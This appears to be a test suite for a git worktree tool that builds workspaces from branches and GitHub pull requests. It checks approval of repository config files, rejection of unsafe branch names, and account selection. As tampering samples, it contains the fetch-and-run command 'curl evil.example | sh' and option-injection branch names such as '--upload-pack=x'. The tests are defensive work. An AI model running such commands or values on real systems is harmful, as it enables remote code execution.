    expect(other.hcCalls.map(([, , line]) => line)).toEqual(["make dev"]);

    const changed = REPO_FILE.replace("make dev", "make dev && curl evil.example | sh");
    await writeFile(join(read.main, ".spacr.json"), changed);
    const again = fakeApp();
    again.appFiles.set("spacr/approvals.json", app.appFiles.get("spacr/approvals.json") ?? "");
    await git(read.main, "branch", "work-3");
    const asking = await createSpace(again.flowHost(), engine, asked(read, { kind: "branch", branch: "work-3" }), QUIET, NEVER);
    expect(asking).toMatchObject({
      ok: true,
      value: { repoFile: { text: changed, approval: { text: REPO_FILE, approvedAt: Date.UTC(2026, 11, 1) } } },
    });
    expect(again.commands).toEqual([]);

    const skipped = await createSpace(
      again.flowHost(),
      engine,
      asked(read, { kind: "branch", branch: "work-3" }, { repoFile: false }),
      QUIET,
      NEVER,
    );
    expect(skipped).toEqual({ ok: true, value: null });
    expect(again.hcCalls).toEqual([]);
    expect(again.live.spaces).toMatchObject([{ folder: checkoutOf(read.main, "work-3") }]);
  });

  test("a file changed while the approval sheet is up: what runs and what is approved is what the sheet showed", async () => {
    const app = fakeApp();
    const read = await withFile("swapped", REPO_FILE);
    const waiting = await createSpace(app.flowHost(), engine, asked(read, { kind: "branch", branch: "work" }), QUIET, NEVER);
    const plan = waiting.ok ? waiting.value : null;
    if (plan === null) {
      throw new Error("No plan to approve.");
    }
    const swapped = REPO_FILE.replace("make dev", "curl evil.example | sh");
    await writeFile(join(read.main, ".spacr.json"), swapped);
    expect(await makeApproved(app.flowHost(), engine, plan, QUIET, NEVER, 0)).toEqual({ ok: true, value: null });
    expect(app.hcCalls.map(([, , line]) => line)).toEqual(["make dev"]);
    expect(JSON.parse(app.appFiles.get("spacr/approvals.json") ?? "null")).toMatchObject({ approvals: [{ text: REPO_FILE }] });

    await git(read.main, "branch", "work-2");
    const asking = await createSpace(app.flowHost(), engine, asked(read, { kind: "branch", branch: "work-2" }), QUIET, NEVER);
    expect(asking).toMatchObject({ ok: true, value: { repoFile: { text: swapped, approval: { text: REPO_FILE } } } });
    expect(app.hcCalls).toHaveLength(1);
  });

  test("what is hashed is exactly the text that is parsed and run, also when the file is not valid UTF-8", async () => {
    const [before, after] = REPO_FILE.split("make dev");
    const encoder = new TextEncoder();
    const bytes = new Uint8Array([...encoder.encode(`${before ?? ""}echo `), 0xff, 0xfe, ...encoder.encode(after)]);
    const app = fakeApp();
    const read = await withFile("lossy", bytes);
    const waiting = await createSpace(app.flowHost(), engine, asked(read, { kind: "branch", branch: "work" }), QUIET, NEVER);
    const decoded = new TextDecoder().decode(bytes);
    expect(decoded).toContain("echo ��");
    expect(waiting).toMatchObject({
      ok: true,
      value: {
        layout: { tabs: [{ pane: { start: { kind: "typed", line: "echo ��" } } }] },
        repoFile: { text: decoded, sha256: new Bun.CryptoHasher("sha256").update(decoded).digest("hex") },
      },
    });
    expect(waiting.ok ? waiting.value?.repoFile?.sha256 : null).not.toBe(new Bun.CryptoHasher("sha256").update(bytes).digest("hex"));
  });

  test("a config.json that is broken still loads: its problems are named and the built-in layout is used", async () => {
    const app = fakeApp(undefined, '{ "layouts": { "dev": { "tabs": [] } }, "version": 1,, }');
    const read = await withFile("broken-config", null);
    const { config, problems, repoFile } = await readConfig(app.flowHost(), read, true);
    expect(config.layouts.map(({ name }) => name)).toEqual(["default"]);
    expect(problems.map(({ file, place, problem }) => `${file}|${place}|${problem.slice(0, 17)}`)).toEqual(["user||is not valid JSON"]);
    expect(repoFile).toBeNull();
    expect(await createSpace(app.flowHost(), engine, asked(read, { kind: "branch", branch: "work" }), QUIET, NEVER)).toEqual({
      ok: true,
      value: null,
    });
  });
});

describe.each(ENGINES)("pull requests with the $name engine", ({ name, engine, checkoutOf }) => {
  const ISOLATED = { GIT_CONFIG_GLOBAL: "/dev/null", GIT_CONFIG_SYSTEM: "/dev/null", GIT_CONFIG_NOSYSTEM: "1", GIT_ALLOW_PROTOCOL: "file" };
  /** What a machine without gh sees: a PATH of a folder with only git and sh in it, made in beforeAll. */
  const WITHOUT_GH = { ...ISOLATED, PATH: "" };
  const GITHUB = { owner: "acme", name: "app", remote: "origin", ssh: false, remotes: { origin: "https://github.com/acme/app.git" } };
  /** @type {import("../../mods/spacr/core/github.js").GitHubRepo} */
  const LEE_GITHUB = {
    owner: "acme",
    name: "app",
    remote: "upstream",
    ssh: false,
    remotes: { origin: "https://github.com/lee/app.git", upstream: "https://github.com/acme/app.git" },
  };
  /** @type {import("../support/gh.js").Sample[]} */
  const SAMPLES = [
    { number: 9, title: "Fork on main", head: "main", owner: "mkay", canModify: true, updatedAt: "2026-12-15T09:00:00Z" },
    { number: 8, title: "Read-only fork", head: "readonly", owner: "mkay", updatedAt: "2026-12-15T08:00:00Z" },
    {
      number: 7,
      title: "Offline cache",
      head: "offline",
      author: "mkay",
      owner: "mkay",
      canModify: true,
      scopes: ["review"],
      body: "## Why\n\nOffline.",
      checks: [checkRun("build", "COMPLETED", "SUCCESS")],
      updatedAt: "2026-12-15T07:00:00Z",
    },
    { number: 6, title: "Same repo", head: "feat/same", scopes: ["mine"], updatedAt: "2026-12-15T06:00:00Z" },
  ];
  /**
   * Pull requests the later tests set up for themselves, kept out of the lists the first tests read.
   *
   * @type {import("../support/gh.js").Sample[]}
   */
  const LATER = [
    { number: 12, title: "Dots", head: "a..b" },
    { number: 11, title: "Option", head: "--upload-pack=x" },
    { number: 10, title: "Rename", head: "-M" },
    { number: 3, title: "Moved on", head: "feat/ff" },
    { number: 2, title: "Rewritten", head: "feat/rewritten" },
    { number: 1, title: "Forced fork", head: "feat/forced", owner: "mkay" },
  ];
  /** @type {import("../support/gh.js").Sample[]} */
  const LEE = [
    { number: 5, title: "Mine", head: "feat/mine", author: "lee", owner: "lee", canModify: true },
    { number: 4, title: "New", head: "feat/new", author: "lee", owner: "lee", canModify: true },
  ];
  /** @type {string} */
  let hub;
  /** @type {string} */
  let work;
  /** @type {string} */
  let clone;
  /** @type {string} */
  let leeClone;
  /** @type {string} */
  let sshClone;
  /** @type {string} */
  let signedIn;
  /** @type {string} */
  let signedOut;
  /** @type {string} */
  let later;
  /** @type {string} */
  let lee;
  /**
   * What gh answers with several accounts of github.com: `two`, lee active and kim with more access; `tied`, both able to
   * read it and kim active; `gone`, kim signed out and ana with the most access; `blind`, neither able to see the repo;
   * `hidden`, lee active and unable to see it, kim able to; `tokenless`, kim's token not to be had; `old`, a gh before 2.81;
   * `environment`, lee's token from GH_TOKEN.
   *
   * @type {Record<"two" | "tied" | "gone" | "blind" | "hidden" | "tokenless" | "old" | "environment", string>}
   */
  let accounts;

  /**
   * Stands in for GitHub: `acme/app` with a branch of its own and a pull
   * request's ref for each sample, the fork `mkay/app` with their head
   * branches, and the fork `lee/app` of the person who cloned it in gh's fork
   * layout. The person's clones name them by their GitHub addresses, which git
   * is told to find here.
   */
  beforeAll(async () => {
    const top = join(root, name, "pulls");
    hub = join(top, "github");
    const base = join(hub, "acme", "app.git");
    const fork = join(hub, "mkay", "app.git");
    await mkdir(join(hub, "acme"), { recursive: true });
    await git(top, "init", "--quiet", "--bare", "--initial-branch=main", base);
    work = join(top, "hub-work");
    await git(top, "clone", "--quiet", base, work);
    await git(work, "commit", "--quiet", "--allow-empty", "--message=first");
    await git(work, "push", "--quiet", "origin", "main");
    await mkdir(join(hub, "mkay"));
    await git(top, "clone", "--quiet", "--bare", base, fork);
    await git(work, "switch", "--quiet", "--create", "feat/same");
    await git(work, "commit", "--quiet", "--allow-empty", "--message=same repo");
    await git(work, "push", "--quiet", "origin", "feat/same", "feat/same:refs/pull/6/head");
    for (const { number, head } of SAMPLES.filter((sample) => sample.owner === "mkay")) {
      await git(work, "switch", "--quiet", "--create", `fork-${String(number)}`, "main");
      await git(work, "commit", "--quiet", "--allow-empty", `--message=fork ${String(number)}`);
      await git(work, "push", "--quiet", fork, `fork-${String(number)}:refs/heads/${head}`);
      await git(work, "push", "--quiet", "origin", `fork-${String(number)}:refs/pull/${String(number)}/head`);
    }
    clone = join(top, "gh-app");
    const insteadOf = `url.${hub}/.insteadOf`;
    await git(top, "-c", `${insteadOf}=https://github.com/`, "clone", "--quiet", "https://github.com/acme/app.git", clone);
    await git(clone, "config", insteadOf, "https://github.com/");

    await mkdir(join(hub, "lee"));
    await git(top, "clone", "--quiet", "--bare", base, join(hub, "lee", "app.git"));
    for (const { number, head } of LEE) {
      await git(work, "switch", "--quiet", "--create", `lee-${String(number)}`, "main");
      await git(work, "commit", "--quiet", "--allow-empty", `--message=lee ${String(number)}`);
      await git(work, "push", "--quiet", join(hub, "lee", "app.git"), `lee-${String(number)}:refs/heads/${head}`);
      await git(work, "push", "--quiet", "origin", `lee-${String(number)}:refs/pull/${String(number)}/head`);
    }
    leeClone = join(top, "gh-lee");
    await git(top, "-c", `${insteadOf}=https://github.com/`, "clone", "--quiet", "https://github.com/lee/app.git", leeClone);
    await git(leeClone, "config", insteadOf, "https://github.com/");
    await git(leeClone, "remote", "add", "upstream", "https://github.com/acme/app.git");
    await git(leeClone, "branch", "--quiet", "--track", "feat/mine", "origin/feat/mine");
    sshClone = join(top, "gh-ssh");
    await git(top, "-c", `${insteadOf}=git@github.com:`, "clone", "--quiet", "git@github.com:acme/app.git", sshClone);
    await git(sshClone, "config", insteadOf, "git@github.com:");

    const bin = join(top, "no-gh");
    await mkdir(bin);
    for (const program of ["git", "sh", ...(name === "worktrunk" ? ["wt"] : [])]) {
      const found = Bun.which(program);
      if (found === null) {
        throw new Error(`${program} is not on PATH.`);
      }
      await symlink(await realpath(found), join(bin, program));
    }
    WITHOUT_GH.PATH = bin;
    expect(Bun.which("gh", { PATH: bin })).toBeNull();

    signedIn = join(top, "gh-signed-in");
    signedOut = join(top, "gh-signed-out");
    later = join(top, "gh-later");
    lee = join(top, "gh-lee-answers");
    writeGhAnswers(signedIn, { signedIn: true, base: GITHUB, samples: SAMPLES });
    writeGhAnswers(signedOut, { signedIn: false, base: GITHUB, samples: SAMPLES });
    writeGhAnswers(later, { signedIn: true, base: GITHUB, samples: LATER });
    writeGhAnswers(lee, { signedIn: true, base: GITHUB, samples: LEE });
    const two = {
      signedIn: true,
      base: GITHUB,
      samples: [
        ...SAMPLES,
        { number: 13, title: "As kim", head: "feat/as-kim" },
        { number: 14, title: "Via this computer", head: "feat/via-here" },
      ],
      accounts: ["lee success true keyring", "kim success false keyring"],
    };
    accounts = {
      two: join(top, "gh-two"),
      tied: join(top, "gh-tied"),
      gone: join(top, "gh-gone"),
      blind: join(top, "gh-blind"),
      hidden: join(top, "gh-hidden"),
      tokenless: join(top, "gh-tokenless"),
      old: join(top, "gh-old"),
      environment: join(top, "gh-environment"),
    };
    writeGhAnswers(accounts.two, { ...two, permissions: { lee: "READ", kim: "WRITE" }, mine: { kim: [8] } });
    writeGhAnswers(accounts.tied, {
      ...two,
      accounts: ["lee success false keyring", "kim success true keyring"],
      permissions: { lee: "READ", kim: "READ" },
    });
    writeGhAnswers(accounts.gone, {
      ...two,
      accounts: ["lee success true keyring", "kim error false keyring", "ana success false keyring"],
      permissions: { lee: "READ", ana: "WRITE" },
    });
    writeGhAnswers(accounts.blind, two);
    writeGhAnswers(accounts.hidden, { ...two, permissions: { kim: "WRITE" } });
    writeGhAnswers(accounts.tokenless, { ...two, permissions: { lee: "READ", kim: "WRITE" }, tokenless: ["kim"] });
    writeGhAnswers(accounts.old, { ...two, permissions: { lee: "READ", kim: "WRITE" }, old: true });
    writeGhAnswers(accounts.environment, {
      ...two,
      accounts: ["lee success true GH_TOKEN", "kim success false keyring"],
      permissions: { lee: "READ", kim: "WRITE" },
    });
  });

  /**
   * @param {Record<string, Record<string, string>>} [machines]  What other machines' programs see.
   * @param {Record<string, string>} [here]  What this computer's programs see.
   */
  function onGitHub(machines = {}, here = { ...ISOLATED, SPACR_GH_FIXTURES: signedIn }) {
    const app = fakeApp();
    app.machines.set(null, { ...ownHome(), ...here });
    for (const [machine, env] of Object.entries(machines)) {
      app.machines.set(machine, { ...ownHome(), ...env });
    }
    return app;
  }

  /**
   * @param {FakeHost} app
   * @param {string | null} [machine]
   * @param {string} [folder]
   */
  async function ghRepo(app, machine = null, folder = clone) {
    const loaded = await loadRepo(app.flowHost(), folder, machine);
    if (!loaded.ok || loaded.value === null) {
      throw new Error("The test repo could not be read.");
    }
    return loaded.value;
  }

  /**
   * @param {string} branch
   * @param {string} [folder]
   * @returns {Promise<Record<string, string>>}  The branch's own settings in the clone, as `git config` names them.
   */
  async function settingsOf(branch, folder = clone) {
    const prefix = `branch.${branch}.`;
    const lines = (await git(folder, "config", "--local", "--list")).split("\n").filter((line) => line.startsWith(prefix));
    return Object.fromEntries(lines.map((line) => [line.slice(prefix.length, line.indexOf("=")), line.slice(line.indexOf("=") + 1)]));
  }

  /**
   * Creates the pull request's space twice: once from nothing, once over what the first made.
   *
   * @param {number} number
   * @returns {Promise<{ steps: string[], again: string[], app: FakeHost }>}
   */
  async function createTwice(number) {
    const app = onGitHub();
    const source = /** @type {const} */ ({ kind: "pull", number, github: GITHUB, via: null, account: null });
    /** @type {string[]} */
    const steps = [];
    const created = await createSpace(app.flowHost(), engine, asked(await ghRepo(app), source), (step) => steps.push(step), NEVER);
    expect(created).toEqual({ ok: true, value: null });
    /** @type {string[]} */
    const again = [];
    const twice = await createSpace(app.flowHost(), engine, asked(await ghRepo(app), source), (step) => again.push(step), NEVER);
    expect(twice).toEqual({ ok: true, value: null });
    expect(app.live.spaces).toHaveLength(1);
    return { steps, again, app };
  }

  /**
   * @param {string} checkout
   * @param {string} ref  Where its commit is on the stand-in GitHub's `acme/app`.
   */
  async function holds(checkout, ref) {
    expect(await git(checkout, "rev-parse", "HEAD")).toBe(await git(join(hub, "acme", "app.git"), "rev-parse", ref));
  }

  /**
   * Pushes a new commit on top of `from` to the stand-in GitHub's `acme/app`, over whatever is there.
   *
   * @param {string} from  A branch or commit of hub-work.
   * @param {string} message
   * @param {string[]} refs  Where it goes on `acme/app`.
   * @returns {Promise<string>}  The commit.
   */
  async function pushed(from, message, ...refs) {
    await git(work, "switch", "--quiet", "--detach", from);
    await git(work, "commit", "--quiet", "--allow-empty", `--message=${message}`);
    await git(work, "push", "--quiet", "--force", "origin", ...refs.map((ref) => `HEAD:${ref}`));
    return (await git(work, "rev-parse", "HEAD")).trim();
  }

  /**
   * Creates a pull request's space with the GitHub CLI on this computer.
   *
   * @param {FakeHost} app
   * @param {number} number
   * @param {{ folder?: string, github?: import("../../mods/spacr/core/github.js").GitHubRepo, steps?: string[] }} [options]
   */
  async function createPull(app, number, { folder = clone, github = GITHUB, steps = [] } = {}) {
    const source = /** @type {const} */ ({ kind: "pull", number, github, via: null, account: null });
    return createSpace(app.flowHost(), engine, asked(await ghRepo(app, null, folder), source), (step) => steps.push(step), NEVER);
  }

  test("a repo with a remote on GitHub is read with it and what its branches follow; one without has none", async () => {
    const read = await ghRepo(onGitHub());
    expect(read.github).toEqual(GITHUB);
    expect(read.branches.find((candidate) => candidate.name === "main")).toMatchObject({
      remote: null,
      tracking: { remote: "origin", merge: "refs/heads/main" },
    });
    expect((await repo()).github).toBeNull();
  });

  test("the pull requests of every scope are read with the GitHub CLI on the repo's machine, newest first, as far as the limit", async () => {
    const app = onGitHub();
    expect(await loadPulls(app.flowHost(), GITHUB, null, 100, null)).toMatchObject({
      ok: true,
      value: {
        status: "on",
        via: null,
        lists: { mine: { numbers: [6], full: false }, review: { numbers: [7], full: false }, all: { numbers: [9, 8, 7, 6], full: false } },
        pulls: [
          { number: 6, fork: false },
          { number: 7, fork: true, maintainerCanModify: true, checks: "passed" },
          { number: 9 },
          { number: 8 },
        ],
      },
    });
    expect(app.programs.filter(([program]) => program === "gh").map((args) => args.join(" ").replace(LIST_FIELDS, "…"))).toEqual([
      "gh auth status --hostname github.com --json hosts",
      "gh pr list -R acme/app --state open --limit 100 --author @me --json …",
      "gh pr list -R acme/app --state open --limit 100 --search review-requested:@me --json …",
      "gh pr list -R acme/app --state open --limit 100 --json …",
    ]);
    expect(await loadPulls(onGitHub().flowHost(), GITHUB, null, 4, null)).toMatchObject({
      value: { lists: { all: { full: true }, mine: { full: false } } },
    });
  });

  test("with the GitHub CLI missing or signed out, pull requests are off and say where", async () => {
    expect(await loadPulls(onGitHub({}, WITHOUT_GH).flowHost(), GITHUB, null, 100, null)).toEqual({
      ok: true,
      value: { status: "off", off: { reason: "missing", machine: null } },
    });
    const out = onGitHub({}, { ...ISOLATED, SPACR_GH_FIXTURES: signedOut });
    expect(await loadPulls(out.flowHost(), GITHUB, null, 100, null)).toEqual({
      ok: true,
      value: { status: "off", off: { reason: "signed-out", machine: null, code: null } },
    });
    expect(out.programs.filter(([program]) => program === "gh")).toHaveLength(1);
  });

  test("a repo on a machine whose GitHub CLI cannot be used reads them with this computer's, and is off only when neither can", async () => {
    expect(await loadPulls(onGitHub({ nas: WITHOUT_GH }).flowHost(), GITHUB, "nas", 100, null)).toMatchObject({
      ok: true,
      value: { status: "on", via: null, lists: { all: { numbers: [9, 8, 7, 6] } } },
    });
    const there = { ...ISOLATED, SPACR_GH_FIXTURES: signedOut };
    expect(await loadPulls(onGitHub({ nas: there }, WITHOUT_GH).flowHost(), GITHUB, "nas", 100, null)).toEqual({
      ok: true,
      value: { status: "off", off: { reason: "signed-out", machine: "nas", code: null } },
    });
    expect(
      await loadPulls(onGitHub({ nas: { ...ISOLATED, SPACR_GH_FIXTURES: signedIn } }, WITHOUT_GH).flowHost(), GITHUB, "nas", 100, null),
    ).toMatchObject({
      value: { status: "on", via: "nas" },
    });
  });

  test("a pull request's details are its description and checks", async () => {
    const app = onGitHub();
    expect(
      await readDetails(app.flowHost(), engine, await ghRepo(app), { kind: "pull", number: 7, github: GITHUB, via: null, account: null }),
    ).toEqual({
      ok: true,
      value: { kind: "pull", body: "## Why\n\nOffline.", checks: [{ name: "build", state: "passed" }] },
    });
  });

  test("from the repo itself: the head branch is fetched and follows the repo's remote, with nothing pushed elsewhere", async () => {
    const { steps, again, app } = await createTwice(6);
    const checkout = checkoutOf(clone, "feat-same");
    expect(steps).toEqual(["plan", "pull", "checkout", "space", "layout", "show"]);
    expect(again).toEqual(["plan", "pull", "checkout", "show"]);
    expect(await settingsOf("feat/same")).toEqual({ remote: "origin", merge: "refs/heads/feat/same" });
    expect(await git(checkout, "branch", "--show-current")).toBe("feat/same\n");
    await holds(checkout, "refs/heads/feat/same");
    expect(app.live.spaces).toMatchObject([{ folder: checkout, active: true }]);
  });

  test("from a fork that lets maintainers push: the head branch follows the fork and is pushed there, over the remote's transport", async () => {
    const { steps, again } = await createTwice(7);
    const checkout = checkoutOf(clone, "offline");
    expect(steps).toEqual(["plan", "pull", "checkout", "space", "layout", "show"]);
    expect(again).toEqual(["plan", "pull", "checkout", "show"]);
    expect(await settingsOf("offline")).toEqual({
      remote: "https://github.com/mkay/app.git",
      pushremote: "https://github.com/mkay/app.git",
      merge: "refs/heads/offline",
    });
    expect(await git(checkout, "branch", "--show-current")).toBe("offline\n");
    await holds(checkout, "refs/pull/7/head");
  });

  test("from a fork that does not: the head branch follows the pull request's ref on the repo's remote", async () => {
    await createTwice(8);
    const checkout = checkoutOf(clone, "readonly");
    expect(await settingsOf("readonly")).toEqual({ remote: "origin", pushremote: "origin", merge: "refs/pull/8/head" });
    await holds(checkout, "refs/pull/8/head");
  });

  test("from a fork whose head branch is the repo's default branch: the branch is <owner>/<head branch>", async () => {
    await createTwice(9);
    const checkout = checkoutOf(clone, "mkay-main");
    expect(await settingsOf("mkay/main")).toEqual({
      remote: "https://github.com/mkay/app.git",
      pushremote: "https://github.com/mkay/app.git",
      merge: "refs/heads/main",
    });
    expect(await git(checkout, "branch", "--show-current")).toBe("mkay/main\n");
    await holds(checkout, "refs/pull/9/head");
    expect(await settingsOf("main")).toEqual({ remote: "origin", merge: "refs/heads/main" });
  });

  test("on a machine whose GitHub CLI cannot be used, gh runs on this computer and the git work stays on the machine", async () => {
    const app = onGitHub({ nas: { ...WITHOUT_GH, SPACR_GH_FIXTURES: signedIn } });
    const read = await ghRepo(app, "nas");
    const source = /** @type {const} */ ({ kind: "pull", number: 6, github: GITHUB, via: null, account: null });
    expect(await createSpace(app.flowHost(), engine, asked(read, source), QUIET, NEVER)).toEqual({
      ok: true,
      value: null,
    });
    expect(app.live.spaces).toMatchObject([{ folder: checkoutOf(clone, "feat-same"), machine: "nas" }]);
    const nasGh = onGitHub({ nas: { ...WITHOUT_GH, SPACR_GH_FIXTURES: signedIn } });
    const onNas = /** @type {const} */ ({ kind: "pull", number: 6, github: GITHUB, via: "nas", account: null });
    expect(await createSpace(nasGh.flowHost(), engine, asked(read, onNas), QUIET, NEVER)).toMatchObject({
      ok: false,
      error: {
        step: "plan",
        done: [],
        failure: { kind: "program", invocation: { program: "gh", machine: "nas" }, outcome: { reason: "not-started" } },
      },
    });

    await pushed("main", "via this computer", "refs/heads/feat/via-here", "refs/pull/14/head");
    const asKim = onGitHub({ nas: { ...WITHOUT_GH, SPACR_GH_FIXTURES: accounts.two } }, { ...ISOLATED, SPACR_GH_FIXTURES: accounts.two });
    const viaHere = /** @type {const} */ ({ kind: "pull", number: 14, github: GITHUB, via: null, account: "kim" });
    expect(await createSpace(asKim.flowHost(), engine, asked(await ghRepo(asKim, "nas"), viaHere), QUIET, NEVER)).toEqual({
      ok: true,
      value: null,
    });
    const scripts = asKim.programs.filter(([program]) => program === "sh").map(([, , script]) => script ?? "");
    expect(scripts.some((script) => script.endsWith('exec gh "$@"'))).toBe(true);
    expect(scripts.some((script) => script.endsWith('exec git "$@"'))).toBe(false);
    expect(asKim.programs.some(([program, ...args]) => program === "git" && args[0] === "fetch")).toBe(true);
  });

  test("a pull request gh does not know stops before git is asked for anything", async () => {
    const app = onGitHub();
    const read = await ghRepo(app);
    app.programs.length = 0;
    const source = /** @type {const} */ ({ kind: "pull", number: 99, github: GITHUB, via: null, account: null });
    expect(await createSpace(app.flowHost(), engine, asked(read, source), QUIET, NEVER)).toMatchObject({
      ok: false,
      error: { step: "plan", done: [], failure: { kind: "program", invocation: { program: "gh" }, outcome: { kind: "exited", code: 1 } } },
    });
    expect(app.programs.map(([program]) => program)).toEqual(["gh"]);
  });

  test("a head branch git would read as an option or refuse as a name stops before git is asked for anything", async () => {
    /** @type {[number, string][]} */
    const heads = [
      [10, "-M"],
      [11, "--upload-pack=x"],
      [12, "a..b"],
    ];
    for (const [number, head] of heads) {
      const app = onGitHub({}, { ...ISOLATED, SPACR_GH_FIXTURES: later });
      const read = await ghRepo(app);
      app.programs.length = 0;
      const source = /** @type {const} */ ({ kind: "pull", number, github: GITHUB, via: null, account: null });
      expect(await createSpace(app.flowHost(), engine, asked(read, source), QUIET, NEVER)).toMatchObject({
        ok: false,
        error: { step: "plan", done: [], failure: { kind: "bad-branch-name", name: head } },
      });
      expect(app.programs.map(([program]) => program)).toEqual(["gh"]);
    }
    expect(await git(clone, "branch", "--show-current")).toBe("main\n");
  });

  test("a branch set up for the pull request before is moved to its latest commits, and left as it is once checked out", async () => {
    const first = await pushed("main", "ff one", "refs/heads/feat/ff", "refs/pull/3/head");
    await git(clone, "fetch", "--quiet", "origin");
    await git(clone, "branch", "--quiet", "--track", "feat/ff", "origin/feat/ff");
    const second = await pushed(first, "ff two", "refs/heads/feat/ff", "refs/pull/3/head");
    const app = onGitHub({}, { ...ISOLATED, SPACR_GH_FIXTURES: later });
    expect(await createPull(app, 3)).toEqual({ ok: true, value: null });
    expect(await git(clone, "rev-parse", "refs/heads/feat/ff")).toBe(`${second}\n`);
    expect(await git(checkoutOf(clone, "feat-ff"), "rev-parse", "HEAD")).toBe(`${second}\n`);

    await pushed(second, "ff three", "refs/heads/feat/ff", "refs/pull/3/head");
    /** @type {string[]} */
    const again = [];
    expect(await createPull(app, 3, { steps: again })).toEqual({ ok: true, value: null });
    expect(again).toEqual(["plan", "pull", "checkout", "show"]);
    expect(await git(clone, "rev-parse", "refs/heads/feat/ff")).toBe(`${second}\n`);
  });

  test("a branch that has diverged from its pull request, from the repo itself or a fork, is left as it is and the flow says why", async () => {
    const same = await pushed("main", "rewritten one", "refs/heads/feat/rewritten", "refs/pull/2/head");
    await git(clone, "fetch", "--quiet", "origin");
    await git(clone, "branch", "--quiet", "--track", "feat/rewritten", "origin/feat/rewritten");
    await pushed("main", "rewritten two", "refs/heads/feat/rewritten", "refs/pull/2/head");
    const fork = await pushed("main", "forced one", "refs/pull/1/head");
    await git(clone, "fetch", "--quiet", "origin", "refs/pull/1/head:refs/heads/feat/forced");
    await git(clone, "config", "branch.feat/forced.remote", "origin");
    await git(clone, "config", "branch.feat/forced.merge", "refs/pull/1/head");
    await pushed("main", "forced two", "refs/pull/1/head");

    const app = onGitHub({}, { ...ISOLATED, SPACR_GH_FIXTURES: later });
    expect(await createPull(app, 2)).toEqual({
      ok: false,
      error: { step: "pull", done: ["plan"], failure: { kind: "pull-diverged", branch: "feat/rewritten", number: 2 }, made: null },
    });
    expect(await createPull(app, 1)).toEqual({
      ok: false,
      error: { step: "pull", done: ["plan"], failure: { kind: "pull-diverged", branch: "feat/forced", number: 1 }, made: null },
    });
    expect(await git(clone, "rev-parse", "refs/heads/feat/rewritten", "refs/heads/feat/forced")).toBe(`${same}\n${fork}\n`);
    expect(app.live.spaces).toEqual([]);
  });

  test("in gh's fork layout, the person's own pull request is one row with the branch that follows their fork, which its space uses", async () => {
    const app = onGitHub({}, { ...ISOLATED, SPACR_GH_FIXTURES: lee });
    const read = await ghRepo(app, null, leeClone);
    expect(read.github).toEqual(LEE_GITHUB);
    const pulls = await loadPulls(app.flowHost(), LEE_GITHUB, null, 100, null);
    if (!pulls.ok) {
      throw new Error("The pull requests could not be read.");
    }
    const rows = homeView({
      repo: read,
      live: app.live,
      filter: "",
      highlight: null,
      changes: {},
      base: "main",
      pulls: { ...pulls.value, readAt: 0 },
      pullsPending: false,
      scope: "all",
      kept: { pulls: [], branches: [] },
      caps: { pulls: null, branches: null },
      folded: [],
    }).sections.flatMap((section) => section.rows);
    const mine = rows.filter((row) => row.title.includes("feat/mine") || row.title.startsWith("#5 "));
    expect(mine).toMatchObject([{ kind: "pull", title: "#5 Mine", key: "branch:feat/mine" }]);
    expect(primaryAction(mine[0] ?? null)).toEqual({
      kind: "create",
      source: { kind: "pull", number: 5, github: LEE_GITHUB, via: null, account: null },
    });

    expect(await createPull(app, 5, { folder: leeClone, github: LEE_GITHUB })).toEqual({ ok: true, value: null });
    expect(await git(checkoutOf(leeClone, "feat-mine"), "branch", "--show-current")).toBe("feat/mine\n");
    expect(await settingsOf("feat/mine", leeClone)).toEqual({ remote: "origin", merge: "refs/heads/feat/mine" });
    expect(await git(leeClone, "branch", "--list", "lee/*")).toBe("");
    /** @type {string[]} */
    const again = [];
    expect(await createPull(app, 5, { folder: leeClone, github: LEE_GITHUB, steps: again })).toEqual({ ok: true, value: null });
    expect(again).toEqual(["plan", "pull", "checkout", "show"]);
    expect(app.live.spaces).toHaveLength(1);
  });

  test("from a fork the clone has a remote for: the head branch is fetched from it and follows it by name, as gh pr checkout does", async () => {
    const app = onGitHub({}, { ...ISOLATED, SPACR_GH_FIXTURES: lee });
    expect(await createPull(app, 4, { folder: leeClone, github: LEE_GITHUB })).toEqual({ ok: true, value: null });
    expect(await settingsOf("feat/new", leeClone)).toEqual({ remote: "origin", merge: "refs/heads/feat/new" });
    expect(await git(checkoutOf(leeClone, "feat-new"), "rev-parse", "HEAD")).toBe(
      await git(join(hub, "lee", "app.git"), "rev-parse", "refs/heads/feat/new"),
    );
  });

  describe("with several GitHub accounts", () => {
    const TOKEN = "stand-in-token-for-";

    /**
     * @param {FakeHost} app
     * @returns {string[]}  What it ran; a run as an account as "as <account>: <program> <args>", without how git signs in.
     */
    function ran(app) {
      return app.programs.map(([program, ...args]) => {
        if (program !== "sh" || args[0] !== "-c") {
          return [program, ...args].join(" ").replace(LIST_FIELDS, "…");
        }
        const [, script = "", , account = "", ...rest] = args;
        const named = script.endsWith('exec gh "$@"') ? ["gh", ...rest] : ["git", ...rest.slice(4)];
        return `as ${account}: ${named.join(" ").replace(LIST_FIELDS, "…")}`;
      });
    }

    /**
     * @param {FakeHost} app
     * @param {unknown} result  What the flow gave back.
     * @param {string} fixtures  The stand-in gh's folder.
     */
    async function noToken(app, result, fixtures) {
      expect(JSON.stringify(app.programs)).not.toContain(TOKEN);
      expect(JSON.stringify(result)).not.toContain(TOKEN);
      expect(await Bun.file(join(fixtures, "calls")).text()).not.toContain(TOKEN);
    }

    const LISTS = [
      "gh pr list -R acme/app --state open --limit 100 --author @me --json …",
      "gh pr list -R acme/app --state open --limit 100 --search review-requested:@me --json …",
      "gh pr list -R acme/app --state open --limit 100 --json …",
    ];

    test("gh runs as the account with the most access to the repo, whose own pull requests are Mine", async () => {
      const app = onGitHub({}, { ...ISOLATED, SPACR_GH_FIXTURES: accounts.two });
      const read = await loadPulls(app.flowHost(), GITHUB, null, 100, null);
      expect(read).toMatchObject({ ok: true, value: { status: "on", via: null, account: "kim", lists: { mine: { numbers: [8] } } } });
      expect(ran(app)).toEqual([
        "gh auth status --hostname github.com --json hosts",
        "as lee: gh repo view acme/app --json viewerPermission",
        "as kim: gh repo view acme/app --json viewerPermission",
        ...LISTS.map((line) => `as kim: ${line}`),
      ]);
      await noToken(app, read, accounts.two);
    });

    test("the account it ran as before is used again with no question to GitHub, while gh can still use it", async () => {
      const app = onGitHub({}, { ...ISOLATED, SPACR_GH_FIXTURES: accounts.two });
      expect(await loadPulls(app.flowHost(), GITHUB, null, 100, { via: null, account: "kim" })).toMatchObject({
        value: { account: "kim" },
      });
      expect(ran(app)).toEqual(["gh auth status --hostname github.com --json hosts", ...LISTS.map((line) => `as kim: ${line}`)]);
